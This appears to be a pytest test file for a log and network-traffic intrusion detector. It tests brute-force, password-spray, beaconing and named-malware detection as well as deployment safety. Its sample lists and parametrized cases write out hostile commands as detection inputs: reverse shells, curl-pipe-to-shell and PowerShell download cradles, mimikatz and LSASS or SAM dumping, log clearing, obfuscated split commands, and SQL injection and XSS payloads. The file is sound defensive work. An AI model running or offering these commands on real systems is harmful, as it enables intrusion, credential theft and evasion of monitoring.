    assert "login_brute_force" in capture_kinds(tmp_path, ftp_capture([b"530 Login incorrect.\r\n"] * 12))


def test_ftp_guess_that_works_is_a_compromise(tmp_path):
    replies = [b"530 Login incorrect.\r\n"] * 8 + [b"230 Login successful.\r\n"]
    assert "compromised_login" in capture_kinds(tmp_path, ftp_capture(replies))


def test_normal_ftp_logins_stay_quiet(tmp_path):
    assert capture_kinds(tmp_path, ftp_capture([b"230 Login successful.\r\n"] * 12)) == set()


def ssh_opens(times):
    return raw_capture([(1766484000 + t, ("10.0.0.9", 50000 + i), ("10.0.0.2", 22), b"", 2) for i, t in enumerate(times)])


def test_ordinary_ssh_sessions_over_a_day_stay_quiet(tmp_path):
    assert capture_kinds(tmp_path, ssh_opens(range(0, 11 * 1800, 1800))) == set()


def test_rapid_ssh_connections_are_still_caught(tmp_path):
    assert "ssh_brute_force" in capture_kinds(tmp_path, ssh_opens(range(0, 66, 6)))


def test_a_file_blocked_by_antivirus_is_explained(monkeypatch, tmp_path):
    api_server.upload_rates.clear()

    def blocked(*_, **__):
        raise OSError(22, "Invalid argument")

    monkeypatch.setattr(api_server.subprocess, "run", blocked)
    monkeypatch.setattr(api_server, "ON_WINDOWS", True)
    reply = api_server.app.test_client().post("/upload", data={"file": (io.BytesIO(b"hello\n"), "a.log")})
    assert reply.status_code == 422 and "antivirus" in reply.get_json()["error"]


def test_errors_do_not_reveal_server_paths():
    api_server.upload_rates.clear()
    reply = api_server.app.test_client().post("/upload", data={"file": (io.BytesIO(b"[1\n[2\n"), "a.json")})
    assert reply.status_code == 400 and set(reply.get_json()) == {"error"}


def test_server_is_private_unless_a_key_is_set():
    assert api_server.listen_address("") == "127.0.0.1"
    assert api_server.listen_address("secret") == "0.0.0.0"


def test_history_list_does_not_reopen_every_report(tmp_path, monkeypatch):
    monkeypatch.setattr(api_server, "REPORTS_DIR", str(tmp_path))
    (tmp_path / "a.json").write_text(json.dumps({"timestamp": "t", "alerts": [{}], "coverage": {"file": "x.log"}}))
    client = api_server.app.test_client()
    first = client.get("/reports").get_json()
    assert first[0]["alert_count"] == 1 and first[0]["file"] == "x.log"
    monkeypatch.setattr(api_server.json, "load", lambda *_: pytest.fail("report was read again"))
    assert client.get("/reports").get_json() == first


# ── Speed must not change what is found ───────────────────────────────────────

ONE_SAMPLE_PER_PATTERN = [
    "${jndi:ldap://x}", "${${a}ndi:x}", "1 UNION/**/ SELECT x", "' or 1=1", "'\tor\t1=1", "\" and 'a'='a'", "x or 2=2", "x and\n3=3",
    "; sleep(5)", "select pg_sleep(5)", "benchmark(9,x)", "extractvalue(1)", "updatexml(1)", "xp_cmdshell", "waitfor  delay",
    "information_schema", "; DROP table x", "../../x", "..\\..\\x", "....//....//x", "/etc/passwd", "/proc/self/environ",
    "php://filter", "win.ini", "<script>", "javascript: alert(", "<img src=x onerror=x", "/dev/tcp/a/1", "nc 1.2.3.4 4 -e /bin/sh",
    "ncat h 1 --exec cmd.exe", "nc h 1 --sh-exec bash", "nc h 1 -c sh", "mkfifo /tmp/f; nc h 1", "socat x exec:sh",
    "python3 -c import socket;os.dup2", "perl -e socket;exec", "ruby -rsocket -e sock;/bin/sh", "Net.Sockets.TCPClient x.GetStream",
    "curl x | sh", "wget x | sudo bash", "bash <(curl x)", "IEX (x).DownloadString", "DownloadString(x) | IEX",
    "certutil -urlcache -f http://x", "mshta http://x", "base64 -d x | sh", "pwsh -enc " + "A" * 24, "powershell -e " + "A" * 24,
    "mimikatz", "sekurlsa::x", "lsadump::x", "procdump -ma lsass", "comsvcs.dll MiniDump", "x-dumpert.exe", "nanodump", "safetykatz",
    "pypykatz", "lazagne", "c:\\lsass_1.dmp", "copy c:\\windows\\system32\\config\\SAM x", "cp /mnt/config/security x", "copy ntds.dit x",
    "reg save hklm\\sam x", "ntdsutil ifm", "auditpol /clear", "wevtutil cl System", "Clear-EventLog x",
    "Set-MpPreference -DisableX 1", "sc stop eventlog", "sc config windefend x", "net user a /add", "New-LocalUser x",
    "wmic /node:x process call create", "psexec \\\\h x", "rundll32 c:\\programdata\\a.dll,Wind", "regsvr32 /s calc",
    "msiexec /q /i http://a.b:8080/x", "Mozilla/4.08 (Charon; Inferno)",
]  # fmt: skip


def test_quick_check_never_hides_a_match():
    for text in ONE_SAMPLE_PER_PATTERN:
        full = {n for n, p in extra_detectors.SIGNATURES if p.search(text)}
        assert full, f"sample matches nothing: {text}"
        for variant in (text, text.upper(), text.lower()):
            full = {n for n, p in extra_detectors.SIGNATURES if p.search(variant)}
            assert full <= set(extra_detectors.possible_checks(variant)), variant


def test_reputation_lookups_stop_when_time_runs_out(monkeypatch):
    calls = []
    monkeypatch.setattr(engine, "_check_abuseipdb", lambda ip: None)
    monkeypatch.setattr(engine, "_check_otx", lambda ip: calls.append(ip))
    monkeypatch.setitem(engine.LOOKUPS, "until", engine.time.monotonic() - 1)
    assert engine.enrich_ip("8.8.8.8", {}, {}, {})[1] == "Not looked up"
    assert calls == []


def test_reputation_lookups_can_be_switched_off(monkeypatch):
    monkeypatch.setattr(engine, "_check_otx", lambda ip: pytest.fail("address was sent out"))
    monkeypatch.setitem(engine.LOOKUPS, "on", False)
    assert engine.enrich_ip("8.8.8.8", {}, {}, {})[1] == "Not looked up"


# ── Very large files ─────────────────────────────────────────────────────────

def test_time_limit_grows_with_the_file_but_never_drops_below_the_setting():
    assert api_server.time_limit(1024) == api_server.SUBPROCESS_TIMEOUT
    assert api_server.time_limit(500 * 1024 * 1024) >= 500


# ── Gaps closed: slow guessing, split commands, named malware ────────────────


def slow_guesses(addresses, user="root"):
    return L(
        f"Dec 23 {i * 3:02d}:00:00 lab sshd[{i + 1}]: Failed password for {user} from {ip} port 4000 ssh2"
        for i, ip in enumerate(addresses)
    )


def test_slow_guessing_from_a_few_outside_addresses_is_caught(tmp_path):
    alert = find(
        run(tmp_path, "auth.log", slow_guesses(f"198.51.100.{i}" for i in range(1, 7)))[1], "password_spray"
    )
    extra_detectors.describe(alert)
    assert alert["severity"] == "medium"


@pytest.mark.parametrize(
    "addresses", [[f"198.51.100.{i}" for i in range(1, 5)], [f"192.168.1.{i}" for i in range(1, 7)]]
)
def test_a_few_or_internal_mistypes_over_a_day_stay_quiet(tmp_path, addresses):
    assert "password_spray" not in kinds(run(tmp_path, "auth.log", slow_guesses(addresses))[1])


def test_someone_travelling_who_logs_in_is_not_slow_guessing(tmp_path):
    lines = slow_guesses([f"198.51.100.{i}" for i in range(1, 7)], "ana").split("\n")
    lines += [x.replace("Failed", "Accepted").replace(":00:00", ":01:00") for x in lines]
    assert "password_spray" not in kinds(run(tmp_path, "auth.log", L(sorted(lines)))[1])


@pytest.mark.parametrize(
    "command,kind",
    [
        ("a=/dev/t; b=cp/1.2.3.4/4444; bash -i >& $a$b 0>&1", "reverse_shell"),
        ("export X='/dev/tcp/1.2.3.4/44'; bash -i >& ${X} 0>&1", "reverse_shell"),
        ("a=cu; b=rl; c=$a$b; $c http://1.2.3.4/x | sh", "download_execute"),
        ("cu''rl http://1.2.3.4/x | ba\"\"sh", "download_execute"),
        ("curl${IFS}http://1.2.3.4/x|sh", "download_execute"),
        ("cmd /c m^imi^katz.exe", "credential_dumping"),
    ],
)
def test_split_up_commands_are_put_back_together(tmp_path, command, kind):
    assert kind in kinds(run(tmp_path, "history.txt", command)[1])


@pytest.mark.parametrize(
    "command",
    [
        "PREFIX=/usr/local; make install DESTDIR=$PREFIX",
        "url=https://example.com/a.tgz; curl -O $url; tar xf a.tgz",
        "for i in 1 2 3; do echo $i; done",
    ],
)
def test_ordinary_shell_variables_stay_quiet(tmp_path, command):
    assert run(tmp_path, "history.txt", command)[1] == []


def test_shell_variables_that_refer_to_each_other_do_not_blow_up():
    text = "; ".join(["a=$b$b$b", "b=$c$c$c", "c=$d$d$d", "d=$a$a$a"] * 5) + " $a"
    assert all(len(v) < 100_000 for v in extra_detectors._variants(text))


def pipe(name, event=17):
    return win_json(
        event, Channel="Microsoft-Windows-Sysmon/Operational", SourceName="Microsoft-Windows-Sysmon",
        PipeName=name, Image="C:\\Windows\\System32\\rundll32.exe",
    )


@pytest.mark.parametrize("name", ["\\MSSE-1a2-server", "\\msagent_8f", "\\postex_ssh_12ab", "\\postex_9c1f", "\\status_4f"])
@pytest.mark.parametrize("event", [17, 18])
def test_cobalt_strike_default_pipes_are_caught(tmp_path, name, event):
    assert kinds(run(tmp_path, "s.json", pipe(name, event) + "\n" + pipe(name, event))[1]) == {"cobalt_strike_pipe"}


@pytest.mark.parametrize("name", ["\\lsass", "\\wkssvc", "\\chrome.1234.5.678", "\\MSSE-server", "\\my_status_1"])
def test_ordinary_pipes_stay_quiet(tmp_path, name):
    assert run(tmp_path, "s.json", pipe(name) + "\n" + pipe(name))[1] == []


@pytest.mark.parametrize(
    "command,family",
    [
        ("rundll32.exe C:\\ProgramData\\121.dll,Wind", "Qakbot"),
        ("rundll32 C:\\Users\\Public\\a.png,Motd", "Qakbot"),
        ("regsvr32 -s calc", "Qakbot"),
        ("mSIexEC /q /I HtTp://ab.cd:8080/x1/PC?ana", "Raspberry Robin"),
    ],
)
def test_loader_commands_are_named(tmp_path, command, family):
    line = win_json(4688, SubjectUserName="ana", NewProcessName="C:\\x.exe", CommandLine=command)
    alert = find(run(tmp_path, "w.json", line + "\n" + line)[1], "malware_trace")
    extra_detectors.describe(alert)
    assert family in alert["meaning"]


@pytest.mark.parametrize(
    "command",
    [
        "rundll32.exe shell32.dll,Control_RunDLL",
        "rundll32.exe C:\\Program Files\\App\\a.dll,Wind",
        "regsvr32 /s C:\\Windows\\System32\\msxml3.dll",
        "msiexec /i https://downloads.example.com/app.msi /qn",
        "msiexec /i http://intranet:8080/app.msi",
    ],
)
def test_ordinary_installers_stay_quiet(tmp_path, command):
    line = win_json(4688, SubjectUserName="ana", NewProcessName="C:\\x.exe", CommandLine=command)
    assert run(tmp_path, "w.json", line + "\n" + line)[1] == []


def named(tmp_path, data, sport=50000, dport=80, src="10.0.0.5", dst="203.0.113.9"):
    records = extract(tmp_path, [frame(src, dst, sport, dport, data)])[1]
    return {r["malware_name"] for r in records if r.get("malware_name")}


CS_CERT = bytes.fromhex("a003020102020408bb00ee300d06092a864886f70d01010b0500")


@pytest.mark.parametrize(
    "data,family",
    [
        (b"POST /submit.php?id=8123 HTTP/1.1\r\nContent-Type: application/octet-stream\r\n\r\nx", "Cobalt Strike"),
        (b'POST / HTTP/1.1\r\nSOAPAction: "http://tempuri.org/Endpoint/EnvironmentSettings"\r\n\r\n', "RedLine Stealer"),
        (b"act=recive_message&ver=4.0&lid=abc--x&j=", "Lumma Stealer"),
        (b"act=receive_message&ver=4.0&lid=abc--x", "Lumma Stealer"),
        (b"POST /a/fre.php HTTP/1.0\r\nUser-Agent: Mozilla/4.08 (Charon; Inferno)\r\n\r\n", "LokiBot"),
        (b"GET / HTTP/1.1\r\nCookie: __gads=3570055661:1:16212:134; _gat=10.0.19041.64; _ga=1.5; _u=50; __io=21_30; _gid=00\r\n\r\n", "IcedID"),
    ],
)
def test_named_malware_traffic_is_caught(tmp_path, data, family):
    assert named(tmp_path, data) == {family}


def test_agent_tesla_mail_is_caught(tmp_path):
    body = b"Time: 1<br>User Name: ana<br>Computer Name: PC1<br>OSFullName: Microsoft Windows 10 Pro<br>CPU: x<br>RAM: 8 GB<br>"
    assert named(tmp_path, body, dport=587) == {"AgentTesla"}


def test_cobalt_strike_default_certificate_blames_the_client(tmp_path):
    records = extract(tmp_path, [frame("203.0.113.9", "10.0.0.5", 443, 50000, b"\x16\x03\x03" + CS_CERT)])[1]
    beacon = next(r for r in records if r.get("malware_name") == "Cobalt Strike")
    assert beacon["id.orig_h"] == "10.0.0.5"


@pytest.mark.parametrize(
    "data",
    [
        b"POST /submit.php?id=8 HTTP/1.1\r\nContent-Type: application/x-www-form-urlencoded\r\n\r\na=1",
        b'POST /s HTTP/1.1\r\nSOAPAction: "http://tempuri.org/IService/GetData"\r\n\r\n',
        b"act=send_message&valid=1",
        b"GET / HTTP/1.1\r\nCookie: __gads=ID=1; _ga=GA1.2; _gid=GA1.2; _gat=1\r\n\r\n",
        b"GET /setup.msi HTTP/1.1\r\nHost: a\r\n\r\n",
    ],
)
def test_ordinary_traffic_is_not_named_as_malware(tmp_path, data):
    assert named(tmp_path, data) == set()


def test_every_malware_signature_can_raise_an_alert():
    assert all(s["confidence"] != "Weak Heuristic" for s in api_server._MALWARE_SIGS)


# ── Regular check-ins ─────────────────────────────────────────────────────────


def checkins(gaps, dest="203.0.113.9"):
    now, lines = 1766484000.0, []
    for gap in gaps:
        now += gap
        lines.append({"ts": now, "id.orig_h": "10.0.0.5", "id.resp_h": dest, "id.resp_p": 443, "proto": "tcp", "pcap_event": "syn"})
    return engine.evaluate_rules(iter(lines))


def test_regular_check_ins_to_one_outside_address_are_reported():
    alert = find(checkins([60 + (i % 3) for i in range(30)]), "regular_checkins")
    extra_detectors.describe(alert)
    assert alert["severity"] == "low" and alert["dest_ip"] == "203.0.113.9"
    assert alert["victim"]["ip"] == "10.0.0.5"


@pytest.mark.parametrize(
    "gaps,dest",
    [
        ([60] * 30, "10.0.0.9"),
        ([60] * 10, "203.0.113.9"),
        ([1] * 200, "203.0.113.9"),
        ([3, 200, 8, 90, 1, 400, 35, 60, 7, 150] * 3, "203.0.113.9"),
    ],
    ids=["inside the network", "too few", "one busy session", "a person browsing"],
)
def test_other_connections_are_not_check_ins(gaps, dest):
    assert "regular_checkins" not in kinds(checkins(gaps, dest))


# ── Ready to deploy ───────────────────────────────────────────────────────────


@pytest.mark.parametrize("folder", ["", "dashboard"])
def test_secrets_and_local_packages_stay_out_of_the_images(folder):
    ignored = read(folder, ".dockerignore").split()
    assert ".env*" in ignored and "**/node_modules" in ignored


def test_compose_is_private_until_someone_opens_it():
    compose = read("docker-compose.yml")
    assert "${OMNILOG_BIND:-127.0.0.1}:5173:80" in compose
    assert "127.0.0.1:5000:5000" in compose


def test_dashboard_server_passes_uploads_through():
    conf = read("dashboard", "nginx.conf.template")
    assert "client_max_body_size ${MAX_UPLOAD_MB}m" in conf
    wait = int(re.search(r"proxy_read_timeout (\d+)s", conf)[1])
    assert wait >= api_server.MAX_ANALYSIS_SECONDS
    assert "X-Forwarded-For $remote_addr" in conf  # replaced, so a visitor cannot fake it


def test_server_will_not_open_to_the_network_without_a_key():
    script = read("run_prod.sh")
    assert "OMNILOG_BIND" in script and "exit 1" in script
    assert "OMNILOG_BIND" in read("docker-compose.yml").split("frontend:")[0]
